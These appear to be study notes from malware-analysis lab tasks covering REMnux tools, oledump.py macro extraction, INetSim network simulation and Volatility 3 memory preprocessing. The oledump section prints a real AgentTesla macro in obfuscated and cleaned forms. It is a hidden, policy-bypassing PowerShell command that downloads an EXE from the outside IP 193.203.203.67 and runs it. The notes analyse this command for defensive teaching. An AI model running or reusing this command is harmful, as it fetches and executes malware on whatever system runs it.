# **🔍 1. Malware Analysis with REMnux VM**

## 🚀 **1. Introduction**

When analyzing potentially **malicious software**, analysts must ensure: ✔ **Accurate results**  
✔ **Secure environment** (avoiding infection)  
✔ **Comprehensive toolset**

For this, we use **REMnux**, a specialized **Linux-based malware analysis distro**.

---

## 🖥 **2. What is REMnux?**

**REMnux** is a **lightweight Linux distribution** specifically designed for: ✔ **Malware analysis**  
✔ **Reverse engineering**  
✔ **Network forensics**

It **eliminates the hassle** of manual installations, offering a **pre-configured environment** with **all essential tools**.

---

## 🛠 **3. REMnux Tools Overview**

REMnux **comes with** various **pre-installed tools**, grouped into:

|**Category**|**Tools Available**|
|---|---|
|**Static Analysis**|`YARA`, `strings`, `hexedit`, `radare2`|
|**Dynamic Analysis**|`INetSim`, `Strace`, `ltrace`, `GDB`|
|**Memory Analysis**|`Volatility`, `Rekall`|
|**Network Analysis**|`Wireshark`, `tcpdump`, `netsniff-ng`|
|**Document Analysis**|`oledump`, `pdfid`, `rtfdump`|

💡 **Why use REMnux?** ✔ **Isolated sandbox** → Protects the host machine.  
✔ **Pre-installed tools** → Saves setup time.  
✔ **Linux-based** → Secure and lightweight.

---

## 🖥 **4. Setting Up REMnux**

To use REMnux: 1️⃣ **Download REMnux VM** → [Official REMnux Site](https://remnux.org/)  
2️⃣ **Import into VirtualBox or VMware**  
3️⃣ **Enable Host-Only Networking** for secure analysis

Alternatively, **use the pre-installed REMnux** in **TryHackMe labs**.

---

## 🔬 **5. Using REMnux for Malware Analysis**

Let's explore **three core analysis types** in REMnux:

---

### **🔹 5.1 Static Analysis (No Execution)**

**Goal:** Examine a file **without running it**.

|**Tool**|**Purpose**|**Example Command**|
|---|---|---|
|`strings`|Extracts readable strings|`strings malware.exe`|
|`file`|Identifies file type|`file malware.exe`|
|`md5sum`|Computes hash|`md5sum malware.exe`|
|`yara`|Scans for malware signatures|`yara -r rules.yar malware.exe`|

💡 **Use Case:**

- Identify **suspicious file types**.
- Extract **hidden strings (C2 URLs, commands, API calls)**.
- Detect malware via **YARA rules**.

---

### **🔹 5.2 Dynamic Analysis (Execution & Behavior Monitoring)**

**Goal:** Run malware in a **controlled environment** to observe behavior.

|**Tool**|**Purpose**|**Example Command**|
|---|---|---|
|`strace`|Traces system calls|`strace -o output.txt ./malware.exe`|
|`ltrace`|Monitors library calls|`ltrace ./malware.exe`|
|`Wireshark`|Captures network activity|`wireshark`|
|`INetSim`|Simulates internet services|`inetsim`|

💡 **Use Case:**

- Track **file manipulations, registry changes, API calls**.
- Identify **network connections (IP, ports, protocols)**.
- Observe **command execution** (e.g., running `PowerShell`).

📌 **Warning:** **NEVER** run malware on your main OS!

---

### **🔹 5.3 Memory Analysis (Detecting In-Memory Threats)**

**Goal:** Analyze **live memory dumps** for hidden malware.

|**Tool**|**Purpose**|**Example Command**|
|---|---|---|
|`Volatility`|Extracts malware from memory|`vol.py -f memory.dmp malfind`|
|`Rekall`|Advanced memory forensics|`rekall -f memory.dmp pslist`|

💡 **Use Case:**

- Identify **hidden processes**.
- Detect **code injection (process hollowing, DLL injection)**.
- Extract **encryption keys, passwords, and shellcode**.

---

## 🛡 **6. Best Practices for Safe Analysis**

✔ Use **isolated VMs** (NEVER your main OS).  
✔ **Disable networking** if unnecessary.  
✔ Take **VM snapshots** before execution.  
✔ Use **sandboxing tools** like `Cuckoo` or `FireEye’s FLARE VM`.  
✔ Cross-check findings with **MITRE ATT&CK & VirusTotal**.

---

## 🎯 **7. Key Takeaways**

✔ **REMnux** is a **pre-configured malware analysis environment**.  
✔ Supports **static, dynamic, and memory analysis**.  
✔ **Safe sandboxing** avoids infecting host systems.  
✔ Essential tools like **YARA, Volatility, INetSim, Wireshark** are included.  
✔ Critical for **reverse engineering, forensic analysis, and malware hunting**.

**💡 Want to practice? Try analyzing a real malware sample in REMnux!** 🕵️‍♂️

---
# **🔍 2. Static Malware Analysis with oledump.py**

## 🚀 **1. Introduction**

When analyzing **potentially malicious Office documents**, attackers often **embed malicious macros** to execute malware when the file is opened. In this task, we will use **oledump.py** to analyze an Excel document (`agenttesla.xlsm`) and extract hidden macros.

💡 **What is oledump.py?**  
**oledump.py** is a Python tool that analyzes **OLE2 files** (also called **Compound File Binary Format**). These files are commonly used in:

- **Microsoft Office documents (DOC, XLS, PPT, XLSM, DOCM)**
- **Embedded VBA Macros**

---

## 🛠 **2. Running oledump.py**

First, navigate to the directory where the **malicious file** is located:

```bash
cd ~/Desktop/tasks/agenttesla
oledump.py agenttesla.xlsm
```

### **📌 oledump.py Output**

```bash
A: xl/vbaProject.bin
 A1:       468 'PROJECT'
 A2:        62 'PROJECTwm'
 A3: m     169 'VBA/Sheet1'
 A4: M     688 'VBA/ThisWorkbook'
 A5:         7 'VBA/_VBA_PROJECT'
 A6:       209 'VBA/dir'
```

### **Understanding the Output:**

✔ `A (xl/vbaProject.bin)`: VBA Macro storage location.  
✔ `M (Capital M)`: **Indicates Macros are present**!  
✔ **Target:** `VBA/ThisWorkbook` (**Stream A4**)

---

## 🔍 **3. Extracting the Malicious Macro**

We need to extract **Stream A4** (`VBA/ThisWorkbook`) because it contains a **macro**.

```bash
oledump.py agenttesla.xlsm -s 4
```

### **📌 Output (Hex Dump)**

The output will be **compressed VBA script**, making it **hard to read**. We need to **decompress it**.

---

## 📜 **4. Decompressing VBA Macro**

To make it **readable**, we use `--vbadecompress`:

```bash
oledump.py agenttesla.xlsm -s 4 --vbadecompress
```

### **📌 Decompressed Macro Sample**

```vb
Sqtnew = "^p*o^*w*e*r*s^^*h*e*l^*l* *^-*W*i*n*^d*o*w^*S*t*y*^l*e* *h*i*^d*d*^e*n^* *-*e*x*^e*c*u*t*^i*o*n*pol^icy* *b*yp^^ass*;* $TempFile* *=* *[*I*O*.*P*a*t*h*]*::GetTem*pFile*Name() | Ren^ame-It^em -NewName { $_ -replace 'tmp$', 'exe' }  Pass*Thru; In^vo*ke-We^bRe*quest -U^ri ""http://193.203.203.67/rt/Doc-3737122pdf.exe"" -Out*File $TempFile; St*art-Proce*ss $TempFile;"
Sqtnew = Replace(Sqtnew, "*", "")
Sqtnew = Replace(Sqtnew, "^", "")
```

✔ This script **downloads a file** (`Doc-3737122pdf.exe`) from `http://193.203.203.67/rt/`  
✔ It **saves it as an EXE**  
✔ Then, it **executes** it using `Start-Process`

---

## 🔧 **5. Decoding the Obfuscated Script**

The macro **uses obfuscation** (`*` and `^` as noise characters).  
We will use **CyberChef** to clean it up.

### **🔹 Steps in CyberChef**

1️⃣ **Input** the **first value of `Sqtnew`**  
2️⃣ Apply `Find/Replace` → Replace `*` with `""`  
3️⃣ Apply `Find/Replace` → Replace `^` with `""`  
4️⃣ **Result: Cleaned PowerShell Command**

### **📌 Cleaned Script**

```powershell
powershell -WindowStyle hidden -executionpolicy bypass; $TempFile = [IO.Path]::GetTempFileName() | Rename-Item -NewName { $_ -replace 'tmp$', 'exe' } PassThru; Invoke-WebRequest -Uri "http://193.203.203.67/rt/Doc-3737122pdf.exe" -OutFile $TempFile; Start-Process $TempFile;
```

---

## 📌 **6. Breaking Down the Malicious Code**

|**Command**|**Purpose**|
|---|---|
|`powershell -WindowStyle hidden`|Hides the PowerShell window|
|`-executionpolicy bypass`|Disables script execution restrictions|
|`$TempFile = [IO.Path]::GetTempFileName()`|Creates a **temporary file**|
|`Rename-Item -NewName { $_ -replace 'tmp$', 'exe' }`|Renames the **temp file to an EXE**|
|`Invoke-WebRequest -Uri "http://193.203.203.67/rt/Doc-3737122pdf.exe" -OutFile $TempFile`|**Downloads a malicious EXE**|
|`Start-Process $TempFile`|**Executes the malware**|

💀 **Dangerous Behavior:**

- **Stealthy execution** (`hidden` mode).
- **Bypasses execution policies** (`bypass`).
- **Downloads & runs malware** from an external server.

---

## 🛡 **7. Preventing VBA Macro Attacks**

✔ **Disable Macros** in Office by default.  
✔ **Use a sandbox (REMnux, FLARE VM) for analysis**.  
✔ **Block PowerShell execution policies**.  
✔ **Monitor network activity for unauthorized file downloads**.  
✔ **Use endpoint protection to detect malicious macros**.

---

## 🎯 **8. Key Takeaways**

✔ **oledump.py** helps extract and analyze **embedded VBA macros**.  
✔ **Macros (capital `M`) indicate suspicious activity**.  
✔ **CyberChef** is useful for **deobfuscating** PowerShell scripts.  
✔ The **malicious macro downloads & runs an EXE** from a remote server.  
✔ Attackers use **PowerShell & Macros for malware execution**.

**💡 Want to practice? Analyze another malicious Office document using oledump.py!** 🔍

---
# **🔍 3. Dynamic Malware Analysis with INetSim**

## 🚀 **1. Introduction**

When performing **dynamic analysis**, it is crucial to observe how **potentially malicious software** interacts with a network. One common malware behavior is **communicating with a remote server** to: ✔ Download additional payloads  
✔ Upload stolen data  
✔ Establish a command-and-control (C2) connection

💡 **INetSim (Internet Services Simulation Suite)** helps simulate a **fake network environment** where malware can operate without exposing a real network to threats.

---

## 🛠 **2. Setting Up INetSim**

We will use **two virtual machines**: 1️⃣ **REMnux VM** → Runs **INetSim** (fake network).  
2️⃣ **AttackBox VM** → Mimics **malware behavior** (connecting & downloading files).

---

## 🔧 **3. Configuring INetSim**

### **Step 1: Get the IP Address of REMnux**

Run the following command:

```bash
ifconfig
```

or

```bash
ip a
```

📌 **Example Output**

```bash
inet 10.10.160.130/24 brd 10.10.160.255 scope global eth0
```

✔ **REMnux IP = `10.10.160.130`** (write this down!)

---

### **Step 2: Update INetSim Configuration**

Edit the **INetSim config file**:

```bash
sudo nano /etc/inetsim/inetsim.conf
```

✔ Find the following line:

```bash
#dns_default_ip 0.0.0.0
```

✔ Remove `#` and **replace `0.0.0.0` with REMnux IP**:

```bash
dns_default_ip 10.10.160.130
```

✔ **Save & Exit:**  
Press `CTRL + O`, then `Enter`, then `CTRL + X`.

---

### **Step 3: Verify Changes**

Run:

```bash
cat /etc/inetsim/inetsim.conf | grep dns_default_ip
```

✔ **Output should be:**

```bash
dns_default_ip 10.10.160.130
```

---

### **Step 4: Start INetSim**

```bash
sudo inetsim
```

✔ **Expected Output**

```
Listening on:   10.10.160.130
Simulation running.
```

**Ignore**: `http_80_tcp - failed!`

🎉 **INetSim is now running!** It is **pretending to be a real server** that malware would communicate with.

---

## 🎯 **4. Testing the Fake Network (AttackBox)**

### **Step 1: Access INetSim Homepage**

From **AttackBox VM**, open a browser and enter:

```
https://10.10.160.130
```

✔ Click **“Accept the Risk and Continue”**  
✔ You should now see the **INetSim Homepage!**

---

### **Step 2: Simulate Malware Downloading a Payload**

Malware often **downloads additional payloads** from a remote server. Let’s mimic this:

```bash
sudo wget https://10.10.160.130/second_payload.zip --no-check-certificate
```

✔ **Expected Output**

```
--2024-09-22 22:18:49--  https://10.10.160.130/second_payload.zip
Connecting to 10.10.160.130:443... connected.
HTTP request sent, awaiting response... 200 OK
Saving to: 'second_payload.zip'
```

✔ A **fake file** is downloaded!

---

### **Step 3: Download Another Payload**

Try downloading **another fake payload**:

```bash
sudo wget https://10.10.160.130/second_payload.ps1 --no-check-certificate
```

✔ **Expected Output**

```
--2024-09-22 22:18:49--  https://10.10.160.130/second_payload.ps1
Saving to: 'second_payload.ps1'
```

📌 **These files are not real malware.** INetSim **simulates** how malware behaves without any actual danger.

---

## 📜 **5. Checking INetSim Logs**

### **Step 1: Stop INetSim**

```bash
CTRL + C
```

✔ **INetSim will stop and generate logs.**

---

### **Step 2: Locate INetSim Reports**

By default, INetSim logs **network activity** in:

```bash
/var/log/inetsim/report/
```

✔ List log files:

```bash
ls /var/log/inetsim/report/
```

✔ Open the latest report:

```bash
sudo cat /var/log/inetsim/report/report.<SESSION_ID>.txt
```

📌 **Example Output**

```
=== Report for session '2594' ===

Real start date            : 2024-09-22 21:04:42
Simulated start date       : 2024-09-22 21:04:42

2024-09-22 21:04:53  HTTPS connection, method: GET, URL: https://10.10.160.130/
2024-09-22 21:16:07  HTTPS connection, method: GET, URL: https://10.10.160.130/test.exe
2024-09-22 21:18:37  HTTPS connection, method: GET, URL: https://10.10.160.130/second_payload.ps1
2024-09-22 21:18:49  HTTPS connection, method: GET, URL: https://10.10.160.130/second_payload.zip
```

### **🔎 What This Log Shows:**

✔ A **fake malware** connected to `10.10.160.130`.  
✔ It **attempted to download payloads** (`.zip`, `.ps1`, `.exe`).  
✔ We **trapped all activity** in the log file!

---

## 🛡 **6. Why Use INetSim?**

✔ **Isolates malware network activity**  
✔ **Mimics a real attack scenario**  
✔ **Prevents real damage to networks**  
✔ **Captures all connections for analysis**

---

## 🎯 **7. Key Takeaways**

✔ **INetSim** simulates **fake network services** for malware analysis.  
✔ **Malware often downloads additional payloads** after infection.  
✔ **Logs help track all connections** made by malware.  
✔ **Security analysts use INetSim** to study malware behavior in a **controlled environment**.

🚀 **Want to go further? Try capturing traffic with Wireshark while INetSim is running!** 🔍

---
# **🕵️ 4. Preprocessing Evidence with Volatility 3**

---

## **🔍 1. Introduction**

When performing **digital forensics**, one of the most **common investigative practices** is **preprocessing** evidence. This means: ✅ Running forensic tools **to extract relevant artifacts**.  
✅ **Saving the output** in text or JSON files for further analysis.  
✅ Automating the process to **speed up investigations**.

One of the most widely used tools in **memory forensics** is **Volatility 3**. It helps extract **processes, DLLs, files, injected code, and more** from memory images.

---

## **🛠 2. Running Volatility 3 Manually**

We will use the **REMnux VM** and analyze a **Windows memory image** named `wcry.mem`.

### **📂 Step 1: Navigate to the Memory Image Directory**

```bash
sudo su
cd /home/ubuntu/Desktop/tasks/Wcry_memory_image/
```

### **📌 Step 2: Run Individual Volatility Plugins**

Below are the **most common Volatility 3 plugins** for Windows **and their purpose**.

| 🔍 **Plugin** | 📌 **Description**                                     |
| ------------- | ------------------------------------------------------ |
| **PsTree**    | Displays processes in a hierarchical tree structure.   |
| **PsList**    | Lists active processes at the time of capture.         |
| **CmdLine**   | Extracts command-line arguments used by processes.     |
| **FileScan**  | Scans memory for file objects.                         |
| **DllList**   | Lists DLLs loaded by each process.                     |
| **PsScan**    | Scans for processes, including hidden/terminated ones. |
| **Malfind**   | Detects injected/malicious code inside processes.      |

#### **🔎 Run Each Plugin Manually**

```bash
vol3 -f wcry.mem windows.pstree.PsTree
vol3 -f wcry.mem windows.pslist.PsList
vol3 -f wcry.mem windows.cmdline.CmdLine
vol3 -f wcry.mem windows.filescan.FileScan
vol3 -f wcry.mem windows.dlllist.DllList
vol3 -f wcry.mem windows.psscan.PsScan
vol3 -f wcry.mem windows.malfind.Malfind
```

✅ **Each command will take 2-3 minutes to run.**  
✅ Results will be displayed in the terminal.

---

## **🤖 3. Automating Preprocessing with a Loop**

Instead of running each plugin **one by one**, let’s automate it!

```bash
for plugin in windows.malfind.Malfind windows.psscan.PsScan windows.pstree.PsTree windows.pslist.PsList windows.cmdline.CmdLine windows.filescan.FileScan windows.dlllist.DllList; do 
    vol3 -q -f wcry.mem $plugin > wcry.$plugin.txt; 
done
```

### **📌 Explanation**

1️⃣ **Creates a variable `$plugin`** containing all the plugins.  
2️⃣ **Runs `vol3` for each plugin** with the `-q` (quiet mode) to hide progress.  
3️⃣ **Saves the output** into a text file (`wcry.plugin_name.txt`).

✅ **After execution**, you’ll have multiple `.txt` files with Volatility results.

---

## **📜 4. Extracting Useful Strings**

Memory images contain **hidden information** such as: 🔹 File paths, usernames, passwords.  
🔹 Registry keys, URLs, malware indicators.  
🔹 Commands executed by an attacker.

The **strings command** extracts printable text from memory.

### **📌 Step 1: Extract ASCII Strings**

```bash
strings wcry.mem > wcry.strings.ascii.txt
```

### **📌 Step 2: Extract Unicode (Little Endian) Strings**

```bash
strings -e l wcry.mem > wcry.strings.unicode_little_endian.txt
```

### **📌 Step 3: Extract Unicode (Big Endian) Strings**

```bash
strings -e b wcry.mem > wcry.strings.unicode_big_endian.txt
```

### **🔍 Why Do This?**

✔ ASCII **(Standard English text)** → Extracts common readable strings.  
✔ **Little Endian Unicode** → Used by **Windows systems**.  
✔ **Big Endian Unicode** → Used by **some malware samples**.

✅ Now, these text files are **ready for deeper analysis**.

---

## **📊 5. Why Preprocessing is Important**

### 🔥 **Advantages of Preprocessing Forensics Data**

✅ **Saves time** – Automates tedious manual work.  
✅ **Creates a structured dataset** – Helps forensic analysts focus on investigation.  
✅ **Detects suspicious activities** – Like **hidden processes, injected code, and malicious files**.  
✅ **Speeds up incident response** – Memory artifacts can reveal **live threats**.

---

## **🎯 6. Key Takeaways**

✔ **Volatility 3** is used to extract **processes, DLLs, files, and hidden malware** from memory.  
✔ **Automating preprocessing** with loops **saves time and organizes results**.  
✔ **Extracting strings** from memory **helps uncover hidden artifacts**.  
✔ Preprocessing makes **forensic analysis more efficient** and **actionable**.

🚀 **Next step? Perform deeper analysis using tools like YARA, Sigcheck, or CyberChef!**